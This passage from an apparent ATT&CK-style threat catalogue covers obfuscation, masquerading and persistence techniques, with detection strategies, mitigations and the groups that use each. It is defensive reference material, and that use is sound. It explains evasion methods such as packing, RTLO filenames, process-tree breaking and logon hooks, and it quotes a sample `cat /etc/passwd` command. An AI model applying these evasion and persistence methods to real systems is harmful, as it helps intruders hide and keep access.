Used by: APT29, Akira, BRONZE BUTLER, Higaisa, Kimsuky, Leviathan

### T1027.002 Software Packing
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may perform software packing or virtual machine software protection to conceal their code. Software packing is a method of compressing or encrypting an executable. Packing an executable changes the file signature in an attempt to avoid signature-based detection. Most decompression techniques decompress the executable code in memory. Virtual machine software protection translates an executable's original code into a special format that only a special virtual machine can run. A virtual machine is then called to run this code. Utilities used to perform software packing are called packers. Example packers are MPRESS and UPX. A more comprehensive list of known packers is available, bu
Detection: Obfuscated Binary Unpacking Detection via Behavioral Patterns - Detection of unpacking behavior through abnormal memory allocation, followed by executable code injection and execution from non-image sections.
Mitigations: Antivirus/Antimalware
Used by: APT29, APT3, APT38, APT39, APT41, Aoqin Dragon

### T1027.003 Steganography
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may use steganography techniques in order to prevent the detection of hidden information. Steganographic techniques can be used to hide data in digital media such as images, audio tracks, video clips, or text files. Duqu was an early example of malware that used steganography. It encrypted the gathered information from a victim's system and hid it within an image before exfiltrating the image to a C2 server. By the end of 2017, a threat group used `Invoke-PSImage` to hide PowerShell commands in an image file (.png) and execute the code on a victim's system. In this particular case the PowerShell code downloaded another obfuscated script to gather intelligence from the victim's ma
Detection: Detection Strategy for Steganographic Abuse in File & Script Execution - Detects execution of image viewers or PowerShell scripts accessing or decoding files with mismatched MIME headers or embedded script-like byte patterns; often correlated with suspicious parent-child process lineage and outbound connections.
Used by: APT-C-36, APT37, Andariel, BRONZE BUTLER, Earth Lusca, Leviathan

### T1027.004 Compile After Delivery
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may attempt to make payloads difficult to discover and analyze by delivering files to victims as uncompiled code. Text-based source code files may subvert analysis and scrutiny from protections targeting executables/binaries. These payloads will need to be compiled before execution; typically via native utilities such as ilasm.exe, csc.exe, or GCC/MinGW. Source code payloads may also be encrypted, encoded, and/or embedded within other files, such as those delivered as a Phishing. Payloads may also be delivered in formats unrecognizable and inherently benign to the native OS (ex: EXEs on macOS/Linux) before later being (re)compiled into a proper executable binary with a bundled co
Detection: Detection Strategy for Compile After Delivery - Source Code to Executable Transformation - Detects compilation activity using csc.exe, ilasm.exe, or msbuild.exe initiated by user-space processes outside typical development environments, followed by execution or network activity from newly written binaries.
Used by: Gamaredon Group, MuddyWater, Rocke, Sea Turtle

### T1027.005 Indicator Removal from Tools
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may remove indicators from tools if they believe their malicious tool was detected, quarantined, or otherwise curtailed. They can modify the tool by removing the indicator and using the updated version that is no longer detected by the target's defensive systems or subsequent targets that may use similar systems. A good example of this is when malware is detected with a file signature and quarantined by anti-virus software. An adversary who can determine that the malware was quarantined because of its file signature may modify the file to explicitly avoid that signature, and then re-use the malware.
Detection: Detection Strategy for Indicator Removal from Tools - Post-AV Evasion Modification - Detection of known tools or malware flagged by antivirus, followed by a near-term drop of a similar binary with modified signature and resumed activity (execution, C2, or persistence).
Used by: APT3, Deep Panda, GALLIUM, OilRig, Patchwork, Turla

### T1027.006 HTML Smuggling
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may smuggle data and files past content filters by hiding malicious payloads inside of seemingly benign HTML files. HTML documents can store large binary objects known as JavaScript Blobs (immutable data that represents raw bytes) that can later be constructed into file-like objects. Data may also be stored in Data URLs, which enable embedding media type or MIME files inline of HTML documents. HTML5 also introduced a download attribute that may be used to initiate file downloads. Adversaries may deliver payloads to victims that bypass security controls through HTML Smuggling by abusing JavaScript Blobs and/or HTML5 download attributes. Security controls such as web content filter
Detection: Detection Strategy for HTML Smuggling via JavaScript Blob + Dynamic File Drop - Detection of browser-based or email client-driven file creation (often from temp directories) following navigation to or execution of HTML files containing JavaScript Blob APIs or base64 Data URLs, with follow-on execution of the dropped pa
Mitigations: Application Isolation and Sandboxing
Used by: APT29

### T1027.007 Dynamic API Resolution
Tactics: stealth. Platforms: Windows.
Adversaries may obfuscate then dynamically resolve API functions called by their malware in order to conceal malicious functionalities and impair defensive analysis. Malware commonly uses various Native API functions provided by the OS to perform various tasks such as those involving processes, files, and other system artifacts. API functions called by malware may leave static artifacts such as strings in payload files. Defensive analysts may also uncover which functions a binary file may execute via an import address table (IAT) or other structures that help dynamically link calling code to the shared modules that provide functions. To avoid static or other defensive analysis, adversaries m
Detection: Detection Strategy for Dynamic API Resolution via Hash-Based Function Lookups - Behavioral chain involving suspicious use of GetProcAddress and LoadLibrary following memory allocation and manual mapping, often paired with low entropy strings, abnormal API use without static import tables, or delayed module load behavio
Used by: Kimsuky, Lazarus Group, Mustang Panda

### T1027.008 Stripped Payloads
Tactics: stealth. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may attempt to make a payload difficult to analyze by removing symbols, strings, and other human readable information. Scripts and executables may contain variable names and other strings that help developers document code functionality. Symbols are often created by an operating system’s `linker` when executable payloads are compiled. Reverse engineers use these symbols and strings to analyze code and to identify functionality in payloads. Adversaries may use stripped payloads in order to make malware analysis more difficult. For example, compilers and other tools may provide features to remove or obfuscate strings and symbols. Adversaries have also used stripped payload formats,
Detection: Detection Strategy for Stripped Payloads Across Platforms - Executable or script payloads lacking symbol information and readable strings that are created or dropped by unusual or short-lived processes.

### T1027.009 Embedded Payloads
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may embed payloads within other files to conceal malicious content from defenses. Otherwise seemingly benign files (such as scripts and executables) may be abused to carry and obfuscate malicious payloads and content. In some cases, embedded payloads may also enable adversaries to Subvert Trust Controls by not impacting execution controls such as digital signatures and notarization tickets. Adversaries may embed payloads in various file formats to hide payloads. This is similar to Steganography, though does not involve weaving malicious content into specific bytes and patterns related to legitimate digital media formats. For example, adversaries have been observed embedding paylo
Detection: Detection Strategy for Embedded Payloads - Detection of executables or scripts containing hidden embedded resources or secondary payloads, often with anomalies in file size vs. functionality or dropped child binaries.
Mitigations: Antivirus/Antimalware; Behavior Prevention on Endpoint
Used by: Lazarus Group, Moonstone Sleet, TA577

### T1027.010 Command Obfuscation
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may obfuscate content during command execution to impede detection. Command-line obfuscation is a method of making strings and patterns within commands and scripts more difficult to signature and analyze. This type of obfuscation can be included within commands executed by delivered payloads (e.g., Phishing and Drive-by Compromise) or interactively via Command and Scripting Interpreter. For example, adversaries may abuse syntax that utilizes various symbols and escape characters (such as spacing, `^`, `+`, `$`, and `%`) to make commands difficult to analyze while maintaining the same intended functionality. Many languages support built-in obfuscation in the form of base64 or URL 
Detection: Detection Strategy for Command Obfuscation - Detection of command-line activity exhibiting syntactic obfuscation patterns, such as excessive escape characters, base64 encoding, command concatenation, or outlier command length and entropy.
Mitigations: Behavior Prevention on Endpoint; Antivirus/Antimalware
Used by: APT19, APT32, APT38, Aquatic Panda, Chimera, Cobalt Group

### T1027.011 Fileless Storage
Tactics: stealth. Platforms: Linux, Windows.
Adversaries may store data in "fileless" formats to conceal malicious activity from defenses. Fileless storage can be broadly defined as any format other than a file. Common examples of non-volatile fileless storage in Windows systems include the Windows Registry, event logs, or WMI repository. Shared memory directories on Linux systems (`/dev/shm`, `/run/shm`, `/var/run`, and `/var/lock`) and volatile directories on Network Devices (`/tmp` and `/volatile`) may also be considered fileless storage, as files written to these directories are mapped directly to RAM and not stored on the disk. Similar to fileless in-memory behaviors such as Reflective Code Loading and Process Injection, fileless 
Detection: Detection Strategy for Fileless Storage via Registry, WMI, and Shared Memory - Detects abuse of fileless storage mechanisms such as Registry keys, WMI classes, and Event Logs used to stage payloads, scripts, or encoded content outside traditional files.
Mitigations: Audit
Used by: APT32, Turla

### T1027.012 LNK Icon Smuggling
Tactics: stealth. Platforms: Windows.
Adversaries may smuggle commands to download malicious payloads past content filters by hiding them within otherwise seemingly benign windows shortcut files. Windows shortcut files (.LNK) include many metadata fields, including an icon location field (also known as the `IconEnvironmentDataBlock`) designed to specify the path to an icon file that is to be displayed for the LNK file within a host directory. Adversaries may abuse this LNK metadata to download malicious payloads. For example, adversaries have been observed using LNK files as phishing payloads to deliver malware. Once invoked (e.g., Malicious File), payloads referenced via external URLs within the LNK icon location field may be d
Detection: Detection Strategy for LNK Icon Smuggling - Correlates LNK file execution with embedded resource extraction or suspicious network activity following initial launch, often leading to payload delivery via disguised icons.
Mitigations: Antivirus/Antimalware; Behavior Prevention on Endpoint
Used by: Gamaredon Group, Kimsuky, Mustang Panda

### T1027.013 Encrypted/Encoded File
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may encrypt or encode files to obfuscate strings, bytes, and other specific patterns to impede detection. Encrypting and/or encoding file content aims to conceal malicious artifacts within a file used in an intrusion. Many other techniques, such as Software Packing, Steganography, and Embedded Payloads, share this same broad objective. Encrypting and/or encoding files could lead to a lapse in detection of static signatures, only for this malicious content to be revealed (i.e., Deobfuscate/Decode Files or Information) at the time of execution/use. This type of file obfuscation can be applied to many file artifacts present on victim hosts, such as malware log/configuration and payl
Detection: Encrypted or Encoded File Payload Detection Strategy - Detection of processes that load or decode encrypted/encoded files in memory and subsequently execute or inject them, indicating payload unpacking or memory-resident malware.
Mitigations: Antivirus/Antimalware; Behavior Prevention on Endpoint
Used by: APT-C-36, APT18, APT19, APT28, APT32, APT33

### T1027.014 Polymorphic Code
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may utilize polymorphic code (also known as metamorphic or mutating code) to evade detection. Polymorphic code is a type of software capable of changing its runtime footprint during code execution. With each execution of the software, the code is mutated into a different version of itself that achieves the same purpose or objective as the original. This functionality enables the malware to evade traditional signature-based defenses, such as antivirus and antimalware tools. Other obfuscation techniques can be used in conjunction with polymorphic code to accomplish the intended effects, including using mutation engines to conduct actions such as Software Packing, Command Obfuscatio
Detection: Detection Strategy for Polymorphic Code Mutation and Execution - Identifies self-modifying executables that exhibit changes in binary hash, entropy, or memory sections during or between executions—often tied to dynamic unpacking or decryption behaviors.
Mitigations: Behavior Prevention on Endpoint; Antivirus/Antimalware

### T1027.015 Compression
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may use compression to obfuscate their payloads or files. Compressed file formats such as ZIP, gzip, 7z, and RAR can compress and archive multiple files together to make it easier and faster to transfer files. In addition to compressing files, adversaries may also compress shellcode directly - for example, in order to store it in a Windows Registry key (i.e., Fileless Storage). In order to further evade detection, adversaries may combine multiple ZIP files into one archive. This process of concatenation creates an archive that appears to be a single archive but in fact contains the central directories of the embedded archives. Some ZIP readers, such as 7zip, may not be able to id
Detection: Detection Strategy for Compressed Payload Creation and Execution - Monitors for compression tool usage (e.g., 7zip, WinRAR, MakeCab) that follows or precedes file modification, suspicious file types (e.g., .exe, .dll) being compressed, or dropped from self-extracting archives followed by immediate executio
Mitigations: Antivirus/Antimalware
Used by: APT38, Gamaredon Group, Higaisa, Kimsuky, Leviathan, Mofang

### T1027.016 Junk Code Insertion
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may use junk code / dead code to obfuscate a malware’s functionality. Junk code is code that either does not execute, or if it does execute, does not change the functionality of the code. Junk code makes analysis more difficult and time-consuming, as the analyst steps through non-functional code instead of analyzing the main code. It also may hinder detections that rely on static code analysis due to the use of benign functionality, especially when combined with Compression or Software Packing. No-Operation (NOP) instructions are an example of dead code commonly used in x86 assembly language. They are commonly used as the 0x90 opcode. When NOPs are added to malware, the disassemb
Detection: Detection Strategy for Junk Code Obfuscation with Suspicious Execution Patterns - Detects the presence of executables with high NOP padding, unusually large binary size for their function, and follow-on execution or memory injection from such files, especially when originating from temp or user-space paths.
Mitigations: Antivirus/Antimalware
Used by: APT-C-36, APT32, APT38, FIN7, Gamaredon Group, Kimsuky

### T1027.017 SVG Smuggling
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may smuggle data and files past content filters by hiding malicious payloads inside of seemingly benign SVG files. SVGs, or Scalable Vector Graphics, are vector-based image files constructed using XML. As such, they can legitimately include `<script>` tags that enable adversaries to include malicious JavaScript payloads. However, SVGs may appear less suspicious to users than other types of executable files, as they are often treated as image files. SVG smuggling can take a number of forms. For example, threat actors may include content that: * Assembles malicious payloads * Downloads malicious payloads * Redirects users to malicious websites * Displays interactive content to user
Detection: Detection Strategy for SVG Smuggling with Script Execution and Delivery Behavior - Detects suspicious SVG file creation or download events followed by script engine execution (e.g., wscript.exe, mshta.exe, rundll32.exe), network callbacks, or browser-based credential collection.
Mitigations: Application Isolation and Sandboxing

### T1027.018 Invisible Unicode
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may abuse invisible or non-printing Unicode characters to conceal malicious content within files, scripts, or text. By inserting characters that do not visibly render, adversaries may hide data, alter how content is interpreted, or make malicious code appear as benign text or whitespace. Adversaries may encode these malicious payloads, using binary, Base64, or custom schemes, to be reconstructed at runtime through scripting features such as JavaScript Proxy traps, `eval()`, or other dynamic execution methods. This technique enables adversaries to evade visual inspection and basic static analysis by hiding malicious encoded content in innocuous text. Unicode is a standardized char
Detection: Detection Strategy for Invisible Unicode - Detection identifies execution of scripts or files that appear visually benign (low printable character ratio) but result in runtime decoding, dynamic evaluation, and subsequent process or network activity. Correlation links script executio

### T1029 Scheduled Transfer
Tactics: exfiltration. Platforms: Linux, macOS, Windows.
Adversaries may schedule data exfiltration to be performed only at certain times of day or at certain intervals. This could be done to blend traffic patterns with normal activity or availability. When scheduled exfiltration is used, other exfiltration techniques likely apply as well to transfer the information out of the network, such as Exfiltration Over C2 Channel or Exfiltration Over Alternative Protocol.
Detection: Detection Strategy for Scheduled Transfer and Recurrent Exfiltration Patterns - Recurring network exfiltration initiated by scheduled or script-based processes exhibiting time-based regularity and consistent external destinations.
Mitigations: Network Intrusion Prevention
Used by: Higaisa

### T1030 Data Transfer Size Limits
Tactics: exfiltration. Platforms: Linux, macOS, Windows, ESXi.
An adversary may exfiltrate data in fixed size chunks instead of whole files or limit packet sizes below certain thresholds. This approach may be used to avoid triggering network data transfer threshold alerts.
Detection: Detection Strategy for Data Transfer Size Limits and Chunked Exfiltration - Adversary uses a process to establish outbound connections that transmit uniform packet sizes at a consistent interval, avoiding threshold-based network alerts.
Mitigations: Network Intrusion Prevention
Used by: APT28, APT41, LuminousMoth, Play, Threat Group-3390

### T1033 System Owner/User Discovery
Tactics: discovery. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may attempt to identify the primary user, currently logged in user, set of users that commonly uses a system, or whether a user is actively using the system. They may do this, for example, by retrieving account usernames or by using OS Credential Dumping. The information may be collected in a number of different ways using other Discovery techniques, because user and username details are prevalent throughout a system and include running process ownership, file/directory ownership, session information, and system logs. Adversaries may use the information from System Owner/User Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary
Detection: Behavioral Detection of User Discovery via Local and Remote Enumeration - Adversary launches built-in system tools (e.g., whoami, query user, net user) or scripts that enumerate user account information via local execution or remote API queries (e.g., WMI, PowerShell).
Used by: APT19, APT3, APT32, APT37, APT38, APT39

### T1036 Masquerading
Tactics: stealth. Platforms: Containers, ESXi, Linux, macOS, Windows.
Adversaries may attempt to manipulate features of their artifacts to make them appear legitimate or benign to users and/or security tools. Masquerading occurs when the name or location of an object, legitimate or malicious, is manipulated or abused for the sake of evading defenses and observation. This may include manipulating file metadata, tricking users into misidentifying the file type, and giving legitimate task or service names. Renaming abusable system utilities to evade security monitoring is also a form of Masquerading.
Detection: Behavioral Detection of Masquerading Across Platforms via Metadata and Execution Discrepancy - Adversary renames LOLBINs or deploys binaries with spoofed file names, internal PE metadata, or misleading icons to appear legitimate. File creation is followed by execution or service registration inconsistent with known usage.
Mitigations: Audit; User Account Management; User Training; Code Signing; Behavior Prevention on Endpoint
Used by: APT28, APT32, Agrius, Aoqin Dragon, BRONZE BUTLER, Contagious Interview

### T1036.001 Invalid Code Signature
Tactics: stealth. Platforms: macOS, Windows.
Adversaries may attempt to mimic features of valid code signatures to increase the chance of deceiving a user, analyst, or tool. Code signing provides a level of authenticity on a binary from the developer and a guarantee that the binary has not been tampered with. Adversaries can copy the metadata and signature information from a signed program, then use it as a template for an unsigned program. Files with invalid code signatures will fail digital signature validation checks, but they may appear more legitimate to users and security tools may improperly handle these files. Unlike Code Signing, this activity will not result in a valid signature.
Detection: Invalid Code Signature Execution Detection via Metadata and Behavioral Context - Execution of binaries with invalid digital signatures, where metadata claims code is signed but validation fails. Behavior is often correlated with suspicious parent processes or unexpected execution paths.
Mitigations: Code Signing
Used by: APT37, The Gentlemen, Windshift

### T1036.002 Right-to-Left Override
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may abuse the right-to-left override (RTLO or RLO) character (U+202E) to disguise a string and/or file name to make it appear benign. RTLO is a non-printing Unicode character that causes the text that follows it to be displayed in reverse. For example, a Windows screensaver executable named `March 25 \u202Excod.scr` will display as `March 25 rcs.docx`. A JavaScript file named `photo_high_re\u202Egnp.js` will be displayed as `photo_high_resj.png`. Adversaries may abuse the RTLO character as a means of tricking a user into executing what they think is a benign file type. A common use of this technique is with Spearphishing Attachment/Malicious File since it can trick both end users
Detection: Right-to-Left Override Masquerading Detection via Filename and Execution Context - Execution of files containing right-to-left override characters (U+202E) to masquerade true file extensions. Often found in phishing payloads or file downloads.
Used by: BRONZE BUTLER, BlackTech, Ferocious Kitten, Ke3chang, Scarlet Mimic

### T1036.003 Rename Legitimate Utilities
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may rename legitimate / system utilities to try to evade security mechanisms concerning the usage of those utilities. Security monitoring and control mechanisms may be in place for legitimate utilities adversaries are capable of abusing, including both built-in binaries and tools such as PSExec, AutoHotKey, and IronPython. It may be possible to bypass those security mechanisms by renaming the utility prior to utilization (ex: rename `rundll32.exe`). An alternative case occurs when a legitimate utility is copied or moved to a different directory and renamed to avoid detections based on these utilities executing from non-standard paths.
Detection: Renamed Legitimate Utility Execution with Metadata Mismatch and Suspicious Path - Execution of binaries where the on-disk filename does not match PE metadata such as OriginalFilename or InternalName. Often observed with renamed LOLBAS or system binaries like rundll32, powershell, or psexec.
Mitigations: Restrict File and Directory Permissions
Used by: APT32, APT38, Daggerfly, GALLIUM, Lazarus Group, menuPass

### T1036.004 Masquerade Task or Service
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may attempt to manipulate the name of a task or service to make it appear legitimate or benign. Tasks/services executed by the Task Scheduler or systemd will typically be given a name and/or description. Windows services will have a service name as well as a display name. Many benign tasks and services exist that have commonly associated names. Adversaries may give tasks or services names that are similar or identical to those of legitimate ones. Tasks or services contain other fields, such as a description, that adversaries may attempt to make appear legitimate.
Detection: Detection of Masqueraded Tasks or Services with Suspicious Naming and Execution - Creation or modification of Windows services or scheduled tasks with names or descriptions mimicking legitimate entries, followed by anomalous execution of untrusted binaries or LOLBAS.
Used by: APT-C-36, APT32, APT41, Aquatic Panda, BITTER, BackdoorDiplomacy

### T1036.005 Match Legitimate Resource Name or Location
Tactics: stealth. Platforms: Containers, ESXi, Linux, macOS, Windows.
Adversaries may match or approximate the name or location of legitimate files, Registry keys, or other resources when naming/placing them. This is done for the sake of evading defenses and observation. This may be done by placing an executable in a commonly trusted directory (ex: under System32) or giving it the name of a legitimate, trusted program (ex: `svchost.exe`). Alternatively, a Windows Registry key may be given a close approximation to a key used by a legitimate program. In containerized environments, a threat actor may create a resource in a trusted namespace or one that matches the naming convention of a container pod or cluster.
Detection: Detection Strategy for Masquerading via Legitimate Resource Name or Location - Detects processes or binaries executed from trusted directories (e.g., System32) or using trusted names (e.g., svchost.exe) where the metadata, hash, or parent process does not align with legitimate activity patterns.
Mitigations: Restrict File and Directory Permissions; Execution Prevention; Code Signing
Used by: APT-C-36, APT1, APT28, APT29, APT32, APT38

### T1036.006 Space after Filename
Tactics: stealth. Platforms: Linux, macOS.
Adversaries can hide a program's true filetype by changing the extension of a file. With certain file types (specifically this does not work with .app extensions), appending a space to the end of a filename will change how the file is processed by the operating system. For example, if there is a Mach-O executable file called `evil.bin`, when it is double clicked by a user, it will launch Terminal.app and execute. If this file is renamed to `evil.txt`, then when double clicked by a user, it will launch with the default text editing application (not executing the binary). However, if the file is renamed to `evil.txt ` (note the space at the end), then when double clicked by a user, the true fi
Detection: Masquerading via Space After Filename - Behavioral Detection Strategy - Detection of file execution where the file name contains a trailing space to masquerade as a known executable. Adversaries may exploit the way command line interpreters handle file names with trailing whitespace.
Used by: APT38

### T1036.007 Double File Extension
Tactics: stealth. Platforms: Windows.
Adversaries may abuse a double extension in the filename as a means of masquerading the true file type. A file name may include a secondary file type extension that may cause only the first extension to be displayed (ex: `File.txt.exe` may render in some views as just `File.txt`). However, the second extension is the true file type that determines how the file is opened and executed. The real file extension may be hidden by the operating system in the file browser (ex: explorer.exe), as well as in any software configured using or similar to the system’s policies. Adversaries may abuse double extensions to attempt to conceal dangerous file types of payloads. A very common usage involves trick
Detection: Detection Strategy for Double File Extension Masquerading - Detects adversary behavior where a file with a benign-looking first extension (e.g., .txt, .jpg) ends with a dangerous second extension (e.g., .exe, .scr), and is subsequently executed. The behavior chain includes file creation with mislead
Mitigations: User Training; Operating System Configuration
Used by: Kimsuky, Mustang Panda

### T1036.008 Masquerade File Type
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may masquerade malicious payloads as legitimate files through changes to the payload's formatting, including the file’s signature, extension, icon, and contents. Various file types have a typical standard format, including how they are encoded and organized. For example, a file’s signature (also known as header or magic bytes) is the beginning bytes of a file and is often used to identify the file’s type. For example, the header of a JPEG file is ` 0xFF 0xD8` and the file extension is either `.JPE`, `.JPEG` or `.JPG`. Adversaries may edit the header’s hex code and/or the file extension of a malicious payload in order to bypass file validation checks and/or input sanitization. Thi
Detection: Detection Strategy for Masquerading via File Type Modification - Detects behavior where files with non-executable or misleading extensions (e.g., .jpg, .txt) are created or modified but subsequently executed as binaries based on internal file headers or abnormal parent process lineage. This includes iden
Mitigations: Behavior Prevention on Endpoint; Antivirus/Antimalware; Execution Prevention
Used by: APT38, BlackByte, MirrorFace, Mustang Panda, Volt Typhoon

### T1036.009 Break Process Trees
Tactics: stealth. Platforms: Linux, macOS.
An adversary may attempt to evade process tree-based analysis by modifying executed malware's parent process ID (PPID). If endpoint protection software leverages the “parent-child" relationship for detection, breaking this relationship could result in the adversary’s behavior not being associated with previous process tree activity. On Unix-based systems breaking this process tree is common practice for administrators to execute software using scripts and programs. On Linux systems, adversaries may execute a series of Native API calls to alter malware's process tree. For example, adversaries can execute their payload without any arguments, call the `fork()` API call twice, then have the pare
Detection: Detection Strategy for Masquerading via Breaking Process Trees - Detects anomalous process execution patterns where a process's parent terminates quickly after process creation or is re-parented to 'init' (PID 1), often indicating double-fork or daemon-style detachment. These behaviors sever the parent-c

### T1036.010 Masquerade Account Name
Tactics: stealth. Platforms: Containers, IaaS, Identity Provider, Linux, macOS, Office Suite, SaaS, Windows.
Adversaries may match or approximate the names of legitimate accounts to make newly created ones appear benign. This will typically occur during Create Account, although accounts may also be renamed at a later date. This may also coincide with Account Access Removal if the actor first deletes an account before re-creating one with the same name. Often, adversaries will attempt to masquerade as service accounts, such as those associated with legitimate software, data backups, or container cluster management. They may also give accounts generic, trustworthy names, such as “admin”, “help”, or “root.” Sometimes adversaries may model account names off of those already existing in the system, as a
Detection: Detection Strategy for Masquerading via Account Name Similarity - Detects adversary behavior where a newly created or renamed user account closely resembles existing service or administrator accounts to blend in and avoid detection. Common patterns include prefix/suffix modifications, homoglyphs, or use o
Mitigations: Audit; User Account Management
Used by: APT3, Dragonfly, Magic Hound, Storm-1811

### T1036.011 Overwrite Process Arguments
Tactics: stealth. Platforms: Linux.
Adversaries may modify a process's in-memory arguments to change its name in order to appear as a legitimate or benign process. On Linux, the operating system stores command-line arguments in the process’s stack and passes them to the `main()` function as the `argv` array. The first element, `argv[0]`, typically contains the process name or path - by default, the command used to actually start the process (e.g., `cat /etc/passwd`). By default, the Linux `/proc` filesystem uses this value to represent the process name. The `/proc/<PID>/cmdline` file reflects the contents of this memory, and tools like `ps` use it to display process information. Since arguments are stored in user-space memory 
Detection: Detection Strategy for Overwritten Process Arguments Masquerading - Detects adversary behavior where the command-line arguments of a running process are overwritten in memory to spoof the process name, typically replacing it with a benign or misleading string. The detection correlates unexpected null byte s

### T1036.012 Browser Fingerprint
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may attempt to blend in with legitimate traffic by spoofing browser and system attributes like operating system, system language, platform, user-agent string, resolution, time zone, etc. The HTTP User-Agent request header is a string that lets servers and network peers identify the application, operating system, vendor, and/or version of the requesting user agent. Adversaries may gather this information through System Information Discovery or by users navigating to adversary-controlled websites, and then use that information to craft their web traffic to evade defenses.
Detection: Detection of Spoofed User-Agent - Process execution without GUI context (e.g., powershell.exe, wscript.exe) generates HTTP traffic with a spoofed User-Agent mimicking a legitimate browser. No corresponding UI application (e.g., msedge.exe) is active or in parent lineage. Th
Mitigations: Audit

### T1037 Boot or Logon Initialization Scripts
Tactics: persistence, privilege-escalation. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may use scripts automatically executed at boot or logon initialization to establish persistence. Initialization scripts can be used to perform administrative functions, which may often execute other programs or send information to an internal logging server. These scripts can vary based on operating system and whether applied locally or remotely. Adversaries may use these scripts to maintain persistence on a single system. Depending on the access configuration of the logon scripts, either local credentials or an administrator account may be necessary. An adversary may also be able to escalate their privileges since some boot or logon initialization scripts run with higher privile
Detection: Boot or Logon Initialization Scripts Detection Strategy - Monitoring modification and execution of user or system logon scripts such as in registry Run keys or startup folders.
Mitigations: Restrict Registry Permissions; Restrict File and Directory Permissions
Used by: APT29, APT41, Rocke, UNC3886

### T1037.001 Logon Script (Windows)
Tactics: persistence, privilege-escalation. Platforms: Windows.
Adversaries may use Windows logon scripts automatically executed at logon initialization to establish persistence. Windows allows logon scripts to be run whenever a specific user or group of users log into a system. This is done via adding a path to a script to the `HKCU\Environment\UserInitMprLogonScript` Registry key. Adversaries may use these scripts to maintain persistence on a single system. Depending on the access configuration of the logon scripts, either local credentials or an administrator account may be necessary.
Detection: Detect Logon Script Modifications and Execution - Detects adversary use of logon script configuration via Group Policy or user object attributes, followed by script execution post-authentication. Behavior includes modification of script path or file, then process execution under user logon
Mitigations: Restrict Registry Permissions
Used by: APT28, Cobalt Group

### T1037.002 Login Hook
Tactics: persistence, privilege-escalation. Platforms: macOS.
Adversaries may use a Login Hook to establish persistence executed upon user logon. A login hook is a plist file that points to a specific script to execute with root privileges upon user logon. The plist file is located in the `/Library/Preferences/com.apple.loginwindow.plist` file and can be modified using the `defaults` command-line utility. This behavior is the same for logout hooks where a script can be executed upon user logout. All hooks require administrator permissions to modify or create hooks. Adversaries can add or insert a path to a malicious script in the `com.apple.loginwindow.plist` file, using the `LoginHook` or `LogoutHook` key-value pair. The malicious script is executed u
Detection: Detection Strategy for Login Hook Persistence on macOS - Detection of persistent login hooks configured via defaults or plist modifications that result in execution of scripts or binaries at user login, breaking expected parent-child process lineage.
Mitigations: Restrict File and Directory Permissions

### T1037.003 Network Logon Script
Tactics: persistence, privilege-escalation. Platforms: Windows.
Adversaries may use network logon scripts automatically executed at logon initialization to establish persistence. Network logon scripts can be assigned using Active Directory or Group Policy Objects. These logon scripts run with the privileges of the user they are assigned to. Depending on the systems within the network, initializing one of these scripts could apply to more than one or potentially all systems. Adversaries may use these scripts to maintain persistence on a network. Depending on the access configuration of the logon scripts, either local credentials or an administrator account may be necessary.
Detection: Detect Network Logon Script Abuse via Multi-Event Correlation on Windows - Correlates Group Policy updates that configure network logon scripts with subsequent remote file execution behaviors triggered by user logons to identify potential persistence or execution chains tied to adversarial manipulation of logon sc
Mitigations: Restrict File and Directory Permissions

### T1037.004 RC Scripts
Tactics: persistence, privilege-escalation. Platforms: macOS, Linux, Network Devices, ESXi.
Adversaries may establish persistence by modifying RC scripts, which are executed during a Unix-like system’s startup. These files allow system administrators to map and start custom services at startup for different run levels. RC scripts require root privileges to modify. Adversaries may establish persistence by adding a malicious binary path or shell commands to `rc.local`, `rc.common`, and other RC scripts specific to the Unix-like distribution. Upon reboot, the system executes the script's contents as root, resulting in persistence. Adversary abuse of RC scripts is especially effective for lightweight Unix-like distributions using the root user as default, such as ESXi hypervisors, IoT,
Detection: Detection Strategy for Boot or Logon Initialization Scripts: RC Scripts - Detection of modified or newly created /etc/rc.local or /etc/init.d scripts followed by suspicious execution during system startup.
Mitigations: Restrict File and Directory Permissions
Used by: APT29, UNC3886, Velvet Ant

### T1037.005 Startup Items
Tactics: persistence, privilege-escalation. Platforms: macOS.
Adversaries may use startup items automatically executed at boot initialization to establish persistence. Startup items execute during the final phase of the boot process and contain shell scripts or other executable files along with configuration information used by the system to determine the execution order for all startup items. This is technically a deprecated technology (superseded by Launch Daemon), and thus the appropriate folder, `/Library/StartupItems` isn’t guaranteed to exist on the system by default, but does appear to exist by default on macOS Sierra. A startup item is a directory whose executable and configuration property list (plist), `StartupParameters.plist`, reside in the
Detection: Detect Modification of macOS Startup Items - Detects the modification or addition of Launch Agents or Startup Items to establish persistence. Adversaries may write plist or executable files to ~/Library/LaunchAgents/, /Library/StartupItems/, or similar directories and configure them t
Mitigations: Restrict File and Directory Permissions

### T1039 Data from Network Shared Drive
Tactics: collection. Platforms: Linux, macOS, Windows.
Adversaries may search network shares on computers they have compromised to find files of interest. Sensitive data can be collected from remote systems via shared network drives (host shared directory, network file server, etc.) that are accessible from the current system prior to Exfiltration. Interactive command shells may be in use, and common functionality within cmd may be used to gather information.
Detection: Detection Strategy for Data from Network Shared Drive - Monitoring of file access to network shares (e.g., C$, Admin$) followed by unusual read or copy operations by processes not typically associated with such activity (e.g., PowerShell, certutil).
Used by: APT28, BRONZE BUTLER, Chimera, Fox Kitten, Gamaredon Group, NIMBUS MANTICORE

### T1040 Network Sniffing
